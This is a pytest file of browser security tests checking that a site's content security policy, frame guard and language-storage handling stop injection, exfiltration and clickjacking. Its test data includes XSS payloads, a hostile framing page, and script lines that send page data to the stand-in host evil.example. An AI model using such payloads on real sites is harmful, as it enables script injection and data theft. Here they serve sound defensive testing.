"""The browser-side defences, attacked for real: the content security policy and the frame guard."""
import pytest
from qa_common import AR_PAGES, PAGES

INJECT = {
    'inline script': "(() => { const s = document.createElement('script'); s.textContent = 'window.__pwned = 1'; document.head.appendChild(s); })()",
    'event handler': "(() => { const i = document.createElement('img'); i.setAttribute('onerror', 'window.__pwned = 1'); i.src = 'x-missing.png'; document.body.appendChild(i); })()",
    'javascript: link': "(() => { const a = document.createElement('a'); a.href = 'javascript:window.__pwned=1'; document.body.appendChild(a); a.click(); })()",
    'remote script': "(() => { const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; document.head.appendChild(s); })()",
    'inline style': "(() => { const s = document.createElement('style'); s.textContent = 'body{display:none}'; document.head.appendChild(s); })()",
    'style attribute': "(() => { document.querySelector('h1').setAttribute('style', 'display:none'); })()",
    'remote stylesheet': "(() => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = 'https://evil.example/x.css'; document.head.appendChild(l); })()",
    'remote image (exfiltration)': "(() => { new Image().src = 'https://evil.example/c?d=' + encodeURIComponent(document.title); })()",
    'fetch (exfiltration)': "fetch('https://evil.example/collect', {method: 'POST', body: 'x'}).catch(() => {})",
    'beacon (exfiltration)': "navigator.sendBeacon('https://evil.example/b', 'x')",
    'websocket': "(() => { try { new WebSocket('wss://evil.example/s'); } catch (e) {} })()",
    'form post': "(() => { const f = document.createElement('form'); f.action = 'https://evil.example/f'; f.method = 'post'; document.body.appendChild(f); f.submit(); })()",
    'base tag': "(() => { const b = document.createElement('base'); b.href = 'https://evil.example/'; document.head.appendChild(b); })()",
    'object embed': "(() => { const o = document.createElement('object'); o.data = 'https://evil.example/x.swf'; document.body.appendChild(o); })()",
    'foreign frame': "(() => { const f = document.createElement('iframe'); f.src = 'https://evil.example/'; document.body.appendChild(f); })()",
    'eval': "setTimeout(function () { try { eval('window.__pwned = 1'); } catch (e) { window.__evalBlocked = 1; } }, 0)",
    'Function constructor': "setTimeout(function () { try { new Function('window.__pwned = 1')(); } catch (e) { window.__evalBlocked = 1; } }, 0)",
    'string timer': "setTimeout(function () { setTimeout('window.__pwned = 1', 0); }, 0)",
    'worker': "(() => { try { new Worker('data:text/javascript,postMessage(1)'); } catch (e) {} })()",
}


@pytest.mark.parametrize('page', PAGES + AR_PAGES)
def test_content_security_policy_stops_every_injection(open_page, page):
    """Simulates a script-injection bug: every one of these must be refused by the browser."""
    for name, attack in INJECT.items():
        s = open_page(page, gl=False, wait=400)
        s.page.evaluate(attack)
        s.page.wait_for_timeout(350)
        assert s.page.evaluate('window.__pwned') is None, f'{name} ran on {page}'
        assert not [u for u in s.requests if 'evil.example' in u and name not in ('remote script', 'remote stylesheet')] or s.csp(), name
        assert s.csp(), f'{name} was not reported as a policy violation on {page}'
        assert s.page.evaluate("getComputedStyle(document.body).display !== 'none' && getComputedStyle(document.querySelector('h1')).display !== 'none'"), name
        assert s.page.evaluate("document.baseURI").startswith('http://127.0.0.1'), name
        s.ctx.close()


def test_no_request_ever_reached_an_outside_host(open_page):
    from qa_common import BLOCKED
    s = open_page(gl=False, wait=300)
    s.page.evaluate("fetch('https://evil.example/collect').catch(() => {})")
    s.page.wait_for_timeout(300)
    assert not [u for u in BLOCKED if 'evil.example' in u], 'the policy refuses before the network is touched'


FRAME = "<!doctype html><title>hostile</title><iframe id=f src='{src}' style='width:900px;height:600px'></iframe>"


@pytest.mark.parametrize('page', PAGES + AR_PAGES)
def test_frame_guard_hides_the_page_inside_a_foreign_frame(browser, base, page):
    """Clickjacking: when the real domain is framed by another site the page hides itself and breaks out.
    The public host cannot send X-Frame-Options, so the guard is in the page."""
    import pathlib
    from qa_common import SITE, install_routes
    ctx = browser.new_context(viewport={'width': 1000, 'height': 700})
    install_routes(ctx, 'en')

    def as_real_domain(route):   # serve the local files under the real name; nothing leaves the machine
        name = route.request.url.split('nasaqvia.com/', 1)[1].split('?')[0] or 'index.html'
        f = SITE / name
        route.fulfill(status=200, path=str(f)) if f.is_file() else route.fulfill(status=404, body='')

    ctx.route('https://nasaqvia.com/**', as_real_domain)
    ctx.route('https://attacker.example/**', lambda r: r.fulfill(status=200, content_type='text/html', body=FRAME.format(src='https://nasaqvia.com/' + page)))
    pg = ctx.new_page()
    pg.goto('https://attacker.example/')
    pg.wait_for_timeout(1500)
    if pg.url == 'https://nasaqvia.com/' + page:
        # the guard was allowed to navigate the top window: the hostile wrapper is gone
        assert pg.evaluate("self === top && getComputedStyle(document.documentElement).display !== 'none'")
    else:
        # current browsers refuse that navigation without a click, so the page stays invisible in the frame
        frame = [f for f in pg.frames if 'nasaqvia.com' in f.url][0]
        assert frame.evaluate("getComputedStyle(document.documentElement).display") == 'none'
        assert frame.evaluate("(() => { const r = document.body.getBoundingClientRect(); return r.width + r.height; })()") == 0, 'nothing to see or click'
    ctx.close()


def test_frame_guard_hides_content_when_it_cannot_break_out(browser):
    """A sandboxed frame cannot navigate its parent: the page must stay invisible there."""
    from qa_common import SITE, install_routes
    ctx = browser.new_context(viewport={'width': 1000, 'height': 700})
    install_routes(ctx, 'en')

    def as_real_domain(route):
        name = route.request.url.split('nasaqvia.com/', 1)[1].split('?')[0] or 'index.html'
        f = SITE / name
        route.fulfill(status=200, path=str(f)) if f.is_file() else route.fulfill(status=404, body='')

    ctx.route('https://nasaqvia.com/**', as_real_domain)
    wrapper = "<!doctype html><title>hostile</title><iframe id=f sandbox='allow-scripts allow-same-origin' src='https://nasaqvia.com/index.html' style='width:900px;height:600px'></iframe>"
    ctx.route('https://attacker.example/**', lambda r: r.fulfill(status=200, content_type='text/html', body=wrapper))
    pg = ctx.new_page()
    pg.goto('https://attacker.example/')
    pg.wait_for_timeout(1500)
    assert pg.url == 'https://attacker.example/'
    frame = [f for f in pg.frames if 'nasaqvia.com' in f.url][0]
    assert frame.evaluate("getComputedStyle(document.documentElement).display") == 'none'
    ctx.close()


@pytest.mark.parametrize('page', PAGES + AR_PAGES)
def test_previews_on_other_hosts_are_not_hidden(open_page, page):
    """The guard is tied to the real domain, so local and preview copies still render in frames."""
    s = open_page(page, gl=False, wait=300)
    assert s.page.evaluate("getComputedStyle(document.documentElement).display") != 'none'


def test_language_storage_cannot_inject_markup(open_page):
    """The saved language is the only stored value; a tampered value must be treated as English."""
    for evil in ['"><img src=x onerror=window.__pwned=1>', 'ar" dir="x', 'javascript:alert(1)', 'AR', ' ar']:
        for page in PAGES:
            s = open_page(page, lang=None, gl=False, wait=100)
            s.page.evaluate("(v) => localStorage.setItem('nasaqvia-lang', v)", evil)
            s.page.reload()
            s.page.wait_for_timeout(250)
            assert s.page.evaluate('[document.documentElement.lang, document.documentElement.dir || "ltr", window.__pwned || null]') == ['en', 'ltr', None], (page, evil)
            s.ctx.close()


def test_links_that_open_new_tabs_cannot_reach_back(open_page):
    for page in PAGES:
        s = open_page(page, gl=False, wait=200)
        bad = s.page.evaluate("[...document.querySelectorAll('a[target=_blank]')].filter(a => !/\\bnoopener\\b/.test(a.rel)).map(a => a.href)")
        assert not bad, (page, bad)
        outside = s.page.evaluate("[...document.querySelectorAll('a[href^=http]')].map(a => new URL(a.href).origin)")
        assert set(outside) <= {'https://wa.me', 'https://t.me', 'https://nasaqvia.app.n8n.cloud', 'https://calendar.google.com', 'https://nasaqvia.com'}, set(outside)


def test_referrer_is_trimmed_for_other_sites(open_page):
    for page in PAGES:
        s = open_page(page, gl=False, wait=200)
        assert s.page.evaluate("document.querySelector('meta[name=referrer]').content") == 'strict-origin-when-cross-origin'
